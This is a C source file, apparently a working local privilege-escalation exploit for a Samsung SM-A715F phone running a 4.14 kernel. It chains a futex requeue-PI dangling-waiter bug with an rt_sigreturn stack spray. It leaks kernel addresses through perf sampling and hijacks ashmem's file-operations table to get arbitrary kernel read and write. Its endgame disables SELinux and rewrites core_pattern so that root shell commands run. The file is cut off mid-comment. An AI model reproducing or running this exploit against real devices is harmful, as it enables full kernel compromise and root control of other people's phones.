// lane11 rt_sigreturn stack-spray trigger for SM-A715F (a71naxx)
//
// Kernel: 4.14.190-27200287-abA715FXXSBDXB1, bootloader A715FXXSBDXB1,
//         4 KB pages, 39-bit VA.  The cmdline *says* nokaslr, but Samsung's own
//         kaslr_early_init (kaslr_imem_addr / kaslr_get_cmdline) slides the
//         image every boot anyway: pass L11_SLIDE=<runtime _text - link _text>.
//         A wrong slide faults *inside* the image range (pte=0) and panics.
// Every constant here is derived in ../a71-lane11.md from THIS phone's shipped
// Image (base _text = 0xffffff8008080000) or from a build of the same source
// with the phone's own config.gz.  Nothing is copied from MatePad/DBY numbers.
//
// What it does (upstream natsuu233/GhostLock-MatePad11, tutorial 3.2-3.4):
//   1. remove_waiter() in this tree clears current->pi_blocked_on instead of
//      waiter->task->pi_blocked_on (fix 3bfdc63936dd absent).  After a
//      FUTEX_CMP_REQUEUE_PI that rolls back with -EDEADLK, thread W keeps a
//      dangling pi_blocked_on pointing at its own kernel stack.
//   2. W then takes a signal; in sys_rt_sigreturn the kernel copies the 512-byte
//      FP/SIMD register file from the user sigframe onto W's kernel stack at the
//      same offset, so the stale rt_mutex_waiter becomes attacker-controlled.
//   3. restore_altstack() then reads uc_stack, which sits in a page we punched
//      out of the page cache and MAP_FIXED onto a disk-backed file page: W
//      sleeps in a page fault (~50 us on UFS) and we get a window.
//   4. sched_setattr(W) -> __sched_setscheduler(pi=true) -> rt_mutex_adjust_pi
//      -> rt_mutex_adjust_prio_chain -> rt_mutex_dequeue ->
//      rb_erase_cached(&waiter->tree_entry, &lock->waiters): one 8-byte write.
//
// Measured geometry (see a71-lane11.md sections 2-6):
//   EL0 syscall entry sp               = stack+0x3ee0
//   sys_rt_sigreturn copy dest         = stack+0x3c70   (entry-0x270)
//   inlined futex_wait_requeue_pi q    = stack+0x3d50   (entry-0x190)
//   => WAITER_IDX = (0x3d50-0x3c70)/8 = 28
//   frame & 0xFFF must be 0xF60 so that uc_stack (frame+0x90) straddles the
//   punched page while uc_sigmask (frame+0xA8) and vregs (frame+0x260) do not.
//
// Modes:
//   l11 calib                 measure the frame offset only; no futex, no spray
//   l11 stack                 full chain + spray + D-state window, no consume
//   l11 shot <layout> <victim> <payload>
//
// Build (Docker, static aarch64):
//   aarch64-linux-gnu-gcc -O2 -static -fno-pie -no-pie -pthread -o l11 l11.c

#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <linux/futex.h>
#include <linux/perf_event.h>

#ifndef FUTEX_WAIT_REQUEUE_PI
#define FUTEX_WAIT_REQUEUE_PI 11
#endif
#ifndef FUTEX_CMP_REQUEUE_PI
#define FUTEX_CMP_REQUEUE_PI 12
#endif
#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif

/* ---------------------------------------------------------------- constants */

/*
 * Samsung's msm-4.14 KASLR ignores "nokaslr" (it seeds from IMEM via
 * kaslr_imem_addr/kaslr_get_cmdline), so the image slides every boot.  Every
 * kernel address below is therefore link-relative plus a runtime slide:
 *
 *     L11_SLIDE=0x130000 ./l11 shot 2 <addr>
 *
 * The slide is `kimage_vaddr - KIMAGE_VADDR - TEXT_OFFSET`, i.e. the value
 * head.S adds in __create_page_tables (`link _text + x23`).  Measured from a
 * panic dump: runtime return address minus link symbol == 0x130000.
 */
#define KTEXT_LINK     0xffffff8008080000UL             /* link-time _text */
#define OFF_INIT_TASK  0x2ba9780UL
#define OFF_LOCK       0x2baa070UL                      /* init_task.pi_waiters */
#define OFF_MODPROBE   0x2bbb058UL
#define OFF_CORE       0x2be7378UL                      /* core_pattern[128] */
/*
 * The int behind core_pattern: kallsyms puts core_name_size at _text+0x2be73f8,
 * i.e. exactly core_pattern + 0x80.  It is the buffer size format_corename()
 * hands to expand_corename(); an observed run left it 0 and do_coredump then
 * died at +0x3bc storing through ZERO_SIZE_PTR (16).  See ash_stage2().
 */
#define OFF_CORE_NAME_SIZE    0x2be73f8UL
#define OFF_CORE_PIPE_LIMIT   0x2ef4910UL
#define OFF_CORE_USES_PID     0x2ef4914UL
#define CORE_BYTES            128         /* sizeof core_pattern */
#define CORE_WMAX             126         /* last even write that stays inside */
#define CORE_PAT_MAX          120         /* room for text + two NULs */
#define OFF_SELINUX_ENFORCING 0x2f7cfb0UL  /* int, not selinux_state.enforcing */
#define OFF_INIT_CRED  0x23b90d0UL         /* struct cred, KDP read-only */
#define OFF_INIT_SEC   0x23b91e0UL         /* init_cred.security (__kdp_ro, readable) */
#define OFF_ROOT_USER  0x2bb95d8UL
#define OFF_INIT_USER_NS 0x2bb9420UL
#define OFF_INIT_GROUPS 0x2bbab08UL

/*
 * ashmem route (a71-lane11.md section 14).  /dev/ashmem is SELinux-denied to
 * shell, but /dev/ashmem<uuid> is the same 10,78 miscdevice and is labelled
 * ashmem_libcutils_device, so shell may open it.
 *
 *   ashmem_misc.fops  -> our fake table in asma->name   (one layout-1 write)
 *   fake .read        -> configfs_read_file = arbitrary kernel read
 *   fake .write       -> configfs_write_file = arbitrary kernel write
 *                        (its flush_write_buffer() dereferences the dentry, so
 *                         the copy must be made to stop with -EFAULT first)
 *
 * The table itself is a full clone of ashmem_fops (owner 0) and the two
 * configfs slots are only installed around our own pread/pwrite, so anything
 * else that opens /dev/ashmem keeps working through it.
 */
#define OFF_ASHMEM_MISC      0x2d98d30UL   /* struct miscdevice (fops at +0x10) */
#define OFF_ASHMEM_FOPS      0x1ae1b20UL   /* the real ashmem_fops            */
#define OFF_ASHMEM_LLSEEK    0x11ea980UL   /* ashmem_llseek                   */
#define OFF_ASHMEM_READ_ITER 0x11eaa28UL   /* ashmem_read_iter                */
#define OFF_ASHMEM_IOCTL     0x11eaae0UL   /* ashmem_ioctl                    */
#define OFF_COMPAT_ASHMEM_IOCTL 0x11eb318UL /* compat_ashmem_ioctl            */
#define OFF_ASHMEM_MMAP      0x11eb368UL   /* ashmem_mmap                     */
#define OFF_ASHMEM_OPEN      0x11eb4d0UL   /* ashmem_open                     */
#define OFF_ASHMEM_RELEASE   0x11eb548UL   /* ashmem_release                  */
#define OFF_CONFIGFS_READ    0x2a1698UL    /* configfs_read_file              */
#define OFF_CONFIGFS_WRITE   0x2a17b8UL    /* configfs_write_file             */
#define MISC_FOPS_OFF        0x10UL
#define ASHMEM_NAME_PREFIX_LEN 11          /* "dev/ashmem/"                   */

/* _IOW(0x77,1,char[256]) / _IOR(0x77,2,...) / _IOW(0x77,3,size_t) / _IO(0x77,4) */
#define ASHMEM_SET_NAME 0x41007701UL
#define ASHMEM_GET_NAME 0x81007702UL
#define ASHMEM_SET_SIZE 0x40087703UL
#define ASHMEM_GET_SIZE 0x00007704UL

#define TSK_CRED       0x818UL             /* task_struct->cred (sys_getuid disasm) */
#define TSK_COMM       0x820UL             /* task_struct->comm (__set_task_comm disasm) */

static unsigned long g_slide;                           /* _text - KTEXT_LINK */
#define KADDR(off)     (KTEXT_LINK + (off) + g_slide)

#define WAITER_IDX     28          /* 512B fpsimd block: qword index of fake waiter */
#define WAITER_QWORDS  10          /* sizeof(rt_mutex_waiter) == 0x50 on 4.14 */
#define SPRAY_QWORDS   64          /* the whole 512-byte vregs block */
#define WANT_PGOFF     0xF60U      /* frame & 0xFFF (forced by uc_stack/uc_sigmask) */

/*
 * Kernel-stack geometry, all relative to the thread's 16 KiB stack top.
 * Layout verified against the shipped Image and against live panic
 * registers (x24 = fake lock, x27 = lock->rb_leftmost):
 *
 *   THREAD_TOP - 0x120  EL0 syscall entry sp
 *   THREAD_TOP - 0x1b0  top of the 512-byte vregs copy    (base+0x200)
 *   THREAD_TOP - 0x2d0  stale rt_mutex_waiter (== spray vregs[28], base+0xe0)
 *   THREAD_TOP - 0x3b0  bottom of the 512-byte vregs copy (base+0)
 *
 * The copy destination is base = THREAD_TOP-0x3b0 and the stale waiter is
 * at base+0xe0 = THREAD_TOP-0x2d0.  Both offsets were corrected from two
 * live panics: with a fake lock placed at THREAD_TOP-0x390 the chain read
 * the right lock pointer out of spray[35] (proving WAITER_IDX == 28 is
 * right), but the lock contents it used were the untouched zeroes at
 * 0x390 instead of the sprayed block at 0x3b0 -> rb_leftmost read as 0.
 * Panic evidence (both runs):
 *   x25 = task->pi_blocked_on = THREAD_TOP - 0x2d0
 *   x24 = waiter->lock       = sprayed value
 *
 * Therefore the fake rt_mutex lives at the BOTTOM of the copied block:
 *   base + 0x00  wait_lock   = 0          (trylock succeeds)
 *   base + 0x08  rb_root     = 0          (empty tree)
 *   base + 0x10  rb_leftmost = waiter     (self: passes BUG_ON, no wakeup)
 *   base + 0x18  owner       = 0          (chain terminates here)
 *
 * Why rb_leftmost == waiter matters (kernel/locking/rtmutex.c):
 *   prerequeue_top_waiter = rt_mutex_top_waiter(lock);   // == waiter
 *   rt_mutex_dequeue(lock, waiter);                      // rb_erase -> write
 *   rt_mutex_enqueue(lock, waiter);                      // rb_leftmost = waiter
 *   if (!rt_mutex_owner(lock)) {
 *           if (prerequeue_top_waiter != rt_mutex_top_waiter(lock))
 *                   wake_up_process(rt_mutex_top_waiter(lock)->task);
 *   }
 * i.e. prerequeue == top, so wake_up_process() is never reached and the
 * waiter needs no valid ->task and no init_task / KASLR-dependent slot.
 *
 * rb_erase_augmented() first does `*leftmost = rb_next(waiter)` because the
 * waiter is the cached leftmost; rb_next() reads waiter->tree_entry.rb_right,
 * so for layout 0 the payload must be readable at payload+0x10 (see below).
 */
#define WAITER_FROM_TOP 0x2d0UL
#define LOCK_FROM_TOP   0x3b0UL            /* == spray base, bottom of block */
#define CRED_DELTA      0xc8UL             /* before the waiter (clobbered) */

/* fake-lock qword indexes inside g_spray (base = spray[0]) */
#define LIDX_LOCK       0
#define LIDX_RBROOT     1
#define LIDX_LEFTMOST   2
#define LIDX_OWNER      3

/* struct cred offsets, all confirmed against the shipped Image */
#define CRED_SIZE       0xc8UL
#define CRED_USAGE      0x00UL
#define CRED_UID        0x04UL
#define CRED_EUID       0x14UL
#define CRED_CAP_INH    0x28UL
#define CRED_CAP_PERM   0x30UL
#define CRED_CAP_EFF    0x38UL
#define CRED_CAP_BSET   0x40UL
#define CRED_CAP_AMB    0x48UL
#define CRED_SECURITY   0x78UL
#define CRED_USER       0x80UL
#define CRED_USER_NS    0x88UL
#define CRED_GROUP_INFO 0x90UL
#define FRAME_OFF      0x80UL      /* ucontext* - frame */
#define VREGS_OFF      16          /* fpsimd_context::vregs */

#define SS_SIZE        0x10000UL   /* initial altstack size, auto-calibrated */
#define MAP_FILE_LEN   0x20000UL   /* altstack mapping window */
#define STORE_FILE_SIZE 0x400000UL /* 4 MiB of zeros, disk-backed */
#define STORE_PATH     "/data/local/tmp/l11store"

/* ---------------------------------------------------------------- perf leak */

/*
 * Unprivileged anchors (a71-lane11.md section 12), same mechanism Linkenpro
 * document: perf_event_paranoid is -1 on this firmware, so uid 2000 can
 * self-sample kernel IPs/registers.
 *
 *   THREAD_TOP = (stack-reg & ~0x3fff) + 0x4000   majority of x29/sp samples
 *   current    = x28                              majority physmap pointer
 *
 * Record layout on 4.14 (no mask word): u64 ip; u64 abi; u64 regs[popcount].
 * sample_regs_intr = bits X0..X30|SP|PC = (1ULL << 33) - 1.
 */
#define PERF_NPG       8
#define PERF_DSZ       (PERF_NPG * 4096UL)
#define REGS_N         33

static int g_perf_fd = -1;
static uint8_t *g_perf_ring;
static uint64_t g_perf_tail;
static int g_perf_on;

/* votes */
static unsigned long g_top_vote[8];
static int g_top_cnt[8];
static int g_top_n;
static unsigned long g_cur_vote[8];
static int g_cur_cnt[8];
static int g_cur_n;
static int g_perf_samples;

/* ashmem x19 votes (same sampler, different filter) */
static int g_asma_mode;
static unsigned long g_asma_vote[8];
static int g_asma_cnt[8];
static int g_asma_n;
static int g_asma_samples;

static int perf_start(void)
{
    struct perf_event_attr a;
    memset(&a, 0, sizeof a);
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof a;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    a.wakeup_events = 1;
    a.sample_regs_intr = (1ULL << REGS_N) - 1;

    g_perf_fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (g_perf_fd < 0)
        return -1;
    g_perf_ring = mmap(NULL, (1 + PERF_NPG) * 4096UL,
                       PROT_READ | PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
    if (g_perf_ring == MAP_FAILED) {
        close(g_perf_fd);
        g_perf_fd = -1;
        return -1;
    }
    ioctl(g_perf_fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(g_perf_fd, PERF_EVENT_IOC_ENABLE, 0);
    g_perf_tail = 0;
    g_perf_on = 1;
    g_top_n = g_cur_n = 0;
    g_perf_samples = 0;
    return 0;
}

static void perf_stop(void)
{
    if (g_perf_fd >= 0) {
        ioctl(g_perf_fd, PERF_EVENT_IOC_DISABLE, 0);
        munmap(g_perf_ring, (1 + PERF_NPG) * 4096UL);
        close(g_perf_fd);
        g_perf_fd = -1;
    }
    g_perf_on = 0;
}

static void vote(unsigned long *vals, int *cnts, int *n, unsigned long v)
{
    int i;
    if (!v)
        return;
    for (i = 0; i < *n; i++)
        if (vals[i] == v) { cnts[i]++; return; }
    if (*n < 8) { vals[*n] = v; cnts[*n] = 1; (*n)++; }
}

static void ring_copy_out(void *dst, size_t off, size_t len)
{
    uint8_t *base = g_perf_ring + 4096;
    size_t first = PERF_DSZ - off;
    if (first > len)
        first = len;
    memcpy(dst, base + off, first);
    if (len > first)
        memcpy((uint8_t *)dst + first, base, len - first);
}

static void perf_drain(void)
{
    struct perf_event_mmap_page *meta = (void *)g_perf_ring;
    uint64_t head;
    uint8_t rec[1024];

    if (!g_perf_on)
        return;
    __sync_synchronize();
    head = meta->data_head;
    while (g_perf_tail < head) {
        struct perf_event_header h;
        uint64_t ip, abi, regs[REGS_N];
        size_t need = sizeof h + 16 + REGS_N * 8;
        size_t p;

        ring_copy_out(&h, g_perf_tail % PERF_DSZ, sizeof h);
        if (h.size < sizeof h || h.size > sizeof rec)
            break;
        ring_copy_out(rec, g_perf_tail % PERF_DSZ, h.size);
        if (h.type == PERF_RECORD_SAMPLE && h.size >= need) {
            p = sizeof h;
            memcpy(&ip, rec + p, 8); p += 8;
            memcpy(&abi, rec + p, 8); p += 8;
            memcpy(regs, rec + p, REGS_N * 8);
            g_perf_samples++;
            if (g_asma_mode) {
                unsigned long off = (unsigned long)ip - g_slide;
                /* ashmem_ioctl body; x19 = file->private_data = asma */
                if (off >= KTEXT_LINK + OFF_ASHMEM_IOCTL &&
                    off < KTEXT_LINK + OFF_ASHMEM_IOCTL + 0x800 &&
                    regs[19] >= 0xffffffc000000000UL &&
                    regs[19] < 0xffffffd000000000UL) {
                    g_asma_samples++;
                    vote(g_asma_vote, g_asma_cnt, &g_asma_n, regs[19]);
                }
            }
            /* x29 and sp both live on the sampled kernel stack */
            for (int k = 0; k < 2; k++) {
                unsigned long r = regs[k ? 31 : 29];
                if (r >= 0xffffff8000000000UL && r < 0xffffffc000000000UL)
                    vote(g_top_vote, g_top_cnt, &g_top_n,
                         (r & ~0x3fffUL) + 0x4000UL);
            }
            /* x28 majority should be current (physmap) */
            if (regs[28] >= 0xffffffc000000000UL &&
                regs[28] < 0xffffffd000000000UL)
                vote(g_cur_vote, g_cur_cnt, &g_cur_n, regs[28]);
        }
        g_perf_tail += h.size;
    }
    meta->data_tail = g_perf_tail;
}

static unsigned long best_vote(unsigned long *vals, int *cnts, int n, int *out_cnt)
{
    int i, b = -1;
    for (i = 0; i < n; i++)
        if (b < 0 || cnts[i] > cnts[b])
            b = i;
    if (b < 0) {
        if (out_cnt) *out_cnt = 0;
        return 0;
    }
    if (out_cnt) *out_cnt = cnts[b];
    return vals[b];
}

/*
 * Run the sampler on the calling thread and return the majority stack top
 * and the majority x28 value.  data_head/data_tail are free-running u64s in
 * 4.14, so g_perf_tail is never wrapped by hand.
 */
static int leak_anchors(unsigned long *top_out, unsigned long *cur_out,
                        int *top_cnt_out, int *cur_cnt_out)
{
    int rounds = 600;

    g_top_n = g_cur_n = 0;
    g_perf_samples = 0;
    if (perf_start() != 0)
        return -1;
    for (int r = 0; r < rounds; r++) {
        for (int i = 0; i < 64; i++)
            (void)syscall(SYS_getpid);
        perf_drain();
    }
    perf_drain();
    perf_stop();

    *top_out = best_vote(g_top_vote, g_top_cnt, g_top_n, top_cnt_out);
    *cur_out = best_vote(g_cur_vote, g_cur_cnt, g_cur_n, cur_cnt_out);
    return 0;
}

/* ------------------------------------------------------- logging (early) */

/* Needed by the ashmem helpers, which sit above the main logging block. */
static unsigned long long g_t0;

static unsigned long long now_ms(void)
{
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (unsigned long long)t.tv_sec * 1000ULL + (unsigned long long)t.tv_nsec / 1000000ULL;
}

#define DBG(fmt, ...) \
    fprintf(stderr, "[%llu] " fmt, now_ms() - g_t0, ##__VA_ARGS__)

/* ------------------------------------------------------------- ashmem route */

static char g_ash_path[512];
static int g_ash_host_fd = -1;          /* owns the fake table in its ->name  */
static unsigned long g_ash_host_asma;   /* leaked address of that ashmem_area */
static int g_ash_dev_fd = -1;           /* opened through the fake table      */
static unsigned char *g_guard;          /* 2 pages, the second one PROT_NONE  */
static int g_ash_calls;
static int g_ash_stage2;
static void ash_stage2(void);
static int read_enforce(void);

static int ash_find_node(void)
{
    DIR *d;
    struct dirent *e;

    g_ash_path[0] = 0;
    d = opendir("/dev");
    if (!d)
        return -1;
    while ((e = readdir(d))) {
        if (!strncmp(e->d_name, "ashmem", 6) && strcmp(e->d_name, "ashmem")) {
            snprintf(g_ash_path, sizeof g_ash_path, "/dev/%s", e->d_name);
            break;
        }
    }
    closedir(d);
    return g_ash_path[0] ? 0 : -1;
}

/*
 * Majority x19 while the calling thread is inside ashmem_ioctl.  Alone this
 * could be a coincidence, but consecutive opens land exactly 0x138
 * (== sizeof(struct ashmem_area)) apart inside one slab page, which no
 * unrelated register value reproduces.
 */
static int ash_leak_asma(int fd, unsigned long *out, int *votes_out)
{
    char name[64];
    int r, i;

    memset(name, 0, sizeof name);
    strcpy(name, "l11asma");

    g_asma_n = 0;
    g_asma_samples = 0;
    g_perf_samples = 0;
    g_asma_mode = 1;
    if (perf_start() != 0) {
        g_asma_mode = 0;
        return -1;
    }
    for (r = 0; r < 1200; r++) {
        for (i = 0; i < 16; i++)
            (void)ioctl(fd, ASHMEM_SET_NAME, name);
        perf_drain();
    }
    perf_drain();
    perf_stop();
    g_asma_mode = 0;

    *out = best_vote(g_asma_vote, g_asma_cnt, g_asma_n, votes_out);
    return (*out && g_asma_samples >= 6) ? 0 : -1;
}

/*
 * ashmem_set_name() ends in strcpy(asma->name + 11, local_name), so a single
 * call writes only a NUL-free prefix plus one terminator.  Emit an arbitrary
 * byte string by writing placeholders for every zero first, then stamping the
 * real NULs from the highest index down: each stamp rewrites [0..p) and zeroes
 * only p, so every earlier byte survives.
 */
static int ash_put_name(int fd, int base, const unsigned char *data, int len)
{
    unsigned char full[256], cur[256];
    int rel = base - ASHMEM_NAME_PREFIX_LEN;
    int total = rel + len;
    int p, q;

    if (rel < 0 || total > 255 || len <= 0)
        return -1;

    memset(full, 'A', sizeof full);
    memcpy(full + rel, data, len);

    memcpy(cur, full, total);
    for (q = rel; q < total; q++)
        if (data[q - rel] == 0)
            cur[q] = 'A';
    cur[total] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, cur) != 0)
        return -1;
    g_ash_calls++;

    for (p = total - 1; p >= rel; p--) {
        if (data[p - rel] != 0)
            continue;
        memcpy(cur, full, p);
        for (q = rel; q < p; q++)
            if (data[q - rel] == 0)
                cur[q] = 'A';
        cur[p] = 0;
        if (ioctl(fd, ASHMEM_SET_NAME, cur) != 0)
            return -1;
        g_ash_calls++;
    }
    return 0;
}

static void put64le(unsigned char *p, unsigned int off, unsigned long v)
{
    memcpy(p + off, &v, 8);
}

/*
 * 4.14 struct file_operations (no mmap_supported_flags):
 *   owner 0x00, llseek 0x08, read 0x10, write 0x18, read_iter 0x20,
 *   write_iter 0x28, iterate 0x30, iterate_shared 0x38, poll 0x40,
 *   unlocked_ioctl 0x48, compat_ioctl 0x50, mmap 0x58, open 0x60,
 *   flush 0x68, release 0x70, fsync 0x78.
 * owner must be 0: misc_open -> fops_get() -> try_module_get(owner).
 * release must stay 0: closing the fd would call ashmem_release() on a
 * struct configfs_buffer.
 */
/*
 * The fake table is a byte-for-byte clone of ashmem_fops with owner == 0, so
 * anything else that opens /dev/ashmem keeps working through it.  The two
 * slots we need (read/write) are swapped to configfs only around our own
 * pread/pwrite, because configfs_write_file() on a zeroed configfs_buffer
 * would store through a NULL page.
 *
 * Field offsets, taken from the shipped Image's .rela.dyn entries for
 * ashmem_fops (no mmap_supported_flags in this 4.14 tree):
 *   +0x00 owner 0   +0x08 llseek   +0x10 read    +0x18 write  +0x20 read_iter
 *   +0x48 ioctl     +0x50 compat   +0x58 mmap    +0x60 open   +0x70 release
 */
#define ASH_TABLE_OFF  0x10        /* asma->name + 0x10 == &configfs_buffer.page */
#define ASH_BUF_LEN    0x38        /* page .. write_in_progress, incl. the mutex */

static int ash_make_table(int with_read, int with_write)
{
    unsigned char tbl[0x80];

    memset(tbl, 0, sizeof tbl);
    put64le(tbl, 0x08, KADDR(OFF_ASHMEM_LLSEEK));
    if (with_read)
        put64le(tbl, 0x10, KADDR(OFF_CONFIGFS_READ));
    if (with_write)
        put64le(tbl, 0x18, KADDR(OFF_CONFIGFS_WRITE));
    put64le(tbl, 0x20, KADDR(OFF_ASHMEM_READ_ITER));
    put64le(tbl, 0x48, KADDR(OFF_ASHMEM_IOCTL));
    put64le(tbl, 0x50, KADDR(OFF_COMPAT_ASHMEM_IOCTL));
    put64le(tbl, 0x58, KADDR(OFF_ASHMEM_MMAP));
    put64le(tbl, 0x60, KADDR(OFF_ASHMEM_OPEN));
    put64le(tbl, 0x70, KADDR(OFF_ASHMEM_RELEASE));

    g_ash_calls = 0;
    {
        int rc = ash_put_name(g_ash_host_fd, ASH_TABLE_OFF, tbl, sizeof tbl);
        DBG("ash: table(rd=%d,wr=%d) rc=%d calls=%d errno=%d\n",
            with_read, with_write, rc, g_ash_calls, errno);
        return rc;
    }
}

/*
 * Point struct configfs_buffer at @page and zero the rest of it: the mutex
 * (uncontended, so its wait_list is never touched), needs_read_fill (a stale 1
 * sends configfs_read_file() into fill_read_buffer -> to_frag(NULL) -> panic)
 * and the in-progress flags.  count (asma->name[0..7], "dev/ashm") stays huge,
 * which is exactly the bound we want for reads.
 */
static int ash_set_buf(unsigned long page)
{
    unsigned char b[ASH_BUF_LEN];
    int rc;

    memset(b, 0, sizeof b);
    memcpy(b, &page, 8);
    rc = ash_put_name(g_ash_dev_fd, ASH_TABLE_OFF, b, sizeof b);
    if (rc != 0)
        DBG("ash: set_buf(0x%lx) FAILED errno=%d calls=%d\n", page, errno, g_ash_calls);
    return rc;
}

/* Two pages; the second is the guard that makes copy_from_user() fail. */
static int ash_guard_init(void)
{
    if (g_guard)
        return 0;
    g_guard = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_guard == MAP_FAILED) {
        g_guard = NULL;
        return -1;
    }
    if (mprotect(g_guard + 0x1000, 0x1000, PROT_NONE) != 0)
        return -1;
    return 0;
}

static int ash_kread(unsigned long addr, void *dst, int n)
{
    unsigned char *p = dst;
    int done = 0;

    if (ash_make_table(1, 0) != 0)
        return -1;
    while (done < n) {
        int chunk = n - done > 0x100 ? 0x100 : n - done;
        ssize_t r;

        if (ash_set_buf(addr + done) != 0)
            break;
        errno = 0;
        r = pread(g_ash_dev_fd, p + done, chunk, 0);
        if (r != chunk) {
            DBG("ash: kread(0x%lx,%d) -> %zd errno=%d\n",
                addr + done, chunk, r, errno);
            break;
        }
        done += chunk;
    }
    ash_make_table(0, 0);
    return done == n ? 0 : -1;
}

/*
 * configfs_write_file() is only safe when fill_write_buffer() stops with
 * -EFAULT, otherwise flush_write_buffer() dereferences the dentry.  A user
 * buffer that ends one byte before a PROT_NONE page makes copy_from_user()
 * fail after the byte before it, and fill_write_buffer() then appends
 * page[count] = 0.  So an even-sized chunk writes exactly `chunk' bytes at
 * @addr, leaves @addr+chunk alone and zeroes @addr+chunk+1; the next chunk
 * covers that gap, and the caller must know the final @addr+n is already 0.
 */
static int ash_kwrite(unsigned long addr, const void *src, int n)
{
    const unsigned char *s = src;
    int done = 0;

    if ((n & 1) || n <= 0)
        return -1;
    /*
     * core_pattern[128] is immediately followed by core_name_size.  A write
     * that reaches it is not survivable: the next core dump dies in
     * do_coredump (see OFF_CORE_NAME_SIZE).  Refuse loudly instead.
     */
    if (addr >= KADDR(OFF_CORE) && addr < KADDR(OFF_CORE) + CORE_BYTES &&
        n > CORE_WMAX) {
        DBG("ash: kwrite REFUSED: %d bytes at 0x%lx would reach core_name_size\n",
            n, addr);
        return -1;
    }
    if (ash_guard_init() != 0)
        return -1;
    if (ash_make_table(0, 1) != 0)
        return -1;
    while (done < n) {
        int chunk = n - done > 16 ? 16 : n - done;
        ssize_t r;

        memcpy(g_guard + 0x1000 - chunk, s + done, chunk);
        if (ash_set_buf(addr + done) != 0)
            break;
        errno = 0;
        r = pwrite(g_ash_dev_fd, g_guard + 0x1000 - chunk, chunk + 1, 0);
        DBG("ash: kwrite chunk @0x%lx len=%d -> %zd errno=%d\n",
            addr + done, chunk, r, errno);
        if (!(r < 0 && errno == EFAULT)) {
            DBG("ash: kwrite(0x%lx,%d) -> %zd errno=%d\n",
                addr + done, chunk, r, errno);
            break;
        }
        done += chunk;
    }
    ash_make_table(0, 0);
    return done == n ? 0 : -1;
}

static void ash_hexdump(const char *tag, const unsigned char *b, int n)
{
    char line[16 * 3 + 1];
    int i, j;

    for (i = 0; i < n; i += 16) {
        for (j = 0; j < 16 && i + j < n; j++)
            snprintf(line + j * 3, 4, "%02x ", b[i + j]);
        line[j * 3] = 0;
        DBG("%s %04x: %s\n", tag, i, line);
    }
}


/* ---------------------------------------------------- core_pattern endgame */

/*
 * The endgame that works without root, without Magisk and without any helper
 * file on the filesystem: one kernel write turns SELinux permissive, a second
 * turns core_pattern into an inline `sh -c` pipe helper, and a crashing child
 * makes the kernel run that string as uid 0 in u:r:kernel:s0.  Everything the
 * helper has to say is appended to a single proof file that we read back while
 * the box is still permissive.
 *
 * Measured kwrite mechanics (a71-lane11.md section 14): an even n writes n
 * bytes at @addr and zeroes @addr+n+1, so every pattern needs at least one NUL
 * *inside* the n bytes.  That is what the padding and CORE_WMAX are for.
 */
static int core_pattern_set(const char *pat)
{
    unsigned char b[CORE_BYTES];
    int len = (int)strlen(pat);
    int n;

    if (len > CORE_PAT_MAX) {
        DBG("ash: pattern too long (%d > %d)\n", len, CORE_PAT_MAX);
        return -1;
    }
    n = (len + 3) & ~1;                    /* text + two NULs, even */
    if (n > CORE_WMAX)
        n = CORE_WMAX;
    memset(b, 0, sizeof b);
    memcpy(b, pat, len);
    DBG("ash: core_pattern <- \"%s\" (%d bytes, writing %d)\n", pat, len, n);
    return ash_kwrite(KADDR(OFF_CORE), b, n);
}

/* Read core_pattern back plus the int behind it; returns core_name_size. */
static int core_report(const char *tag)
{
    unsigned char raw[CORE_BYTES + 8];
    char pat[CORE_BYTES + 1];
    unsigned int uses_pid = 0xdeadbeef, pipe_limit = 0xdeadbeef;
    int cns = -1;

    memset(raw, 0, sizeof raw);
    if (ash_kread(KADDR(OFF_CORE), raw, (int)sizeof raw) != 0) {
        DBG("ash: %s: core read FAILED\n", tag);
        return -1;
    }
    memcpy(pat, raw, CORE_BYTES);
    pat[CORE_BYTES] = 0;
    memcpy(&cns, raw + CORE_BYTES, 4);
    (void)ash_kread(KADDR(OFF_CORE_USES_PID), &uses_pid, 4);
    (void)ash_kread(KADDR(OFF_CORE_PIPE_LIMIT), &pipe_limit, 4);
    DBG("ash: %s: core_pattern=\"%s\" core_name_size=%d uses_pid=%u pipe_limit=%u\n",
        tag, pat, cns, uses_pid, pipe_limit);
    ash_hexdump("ash: core+0x70", raw + 0x70, 0x18);
    return cns;
}

/*
 * do_coredump() only tests expand_corename() for NULL, and krealloc(NULL, 0)
 * returns ZERO_SIZE_PTR (include/linux/slab.h), so core_name_size == 0 turns
 * every core dump into a store through 0x10 -> Oops in do_coredump+0x3bc ->
 * panic.  Seen live on this phone.  Re-arm the 128-byte compile-time default
 * before anything is allowed to crash.
 */
static int core_arm_size(int cns, int need)
{
    unsigned char v[2] = { 0x80, 0x00 };
    int got = -1;

    if (cns >= need && cns <= 0x10000)
        return 0;
    DBG("ash: core_name_size=%d cannot hold a %d-byte pattern; arming 128\n",
        cns, need);
    if (ash_kwrite(KADDR(OFF_CORE_NAME_SIZE), v, 2) != 0) {
        DBG("ash: core_name_size arm FAILED\n");
        return -1;
    }
    (void)ash_kread(KADDR(OFF_CORE_NAME_SIZE), &got, 4);
    DBG("ash: core_name_size=%d after arm\n", got);
    return (got >= need && got <= 0x10000) ? 0 : -1;
}

/*
 * call_usermodehelper() splits the pattern on whitespace *before* exec, and
 * `sh -c` then takes only the first token as its command string.  So
 * `|/system/bin/sh -c "id>/data/P;…"` is silently useless: sh receives the
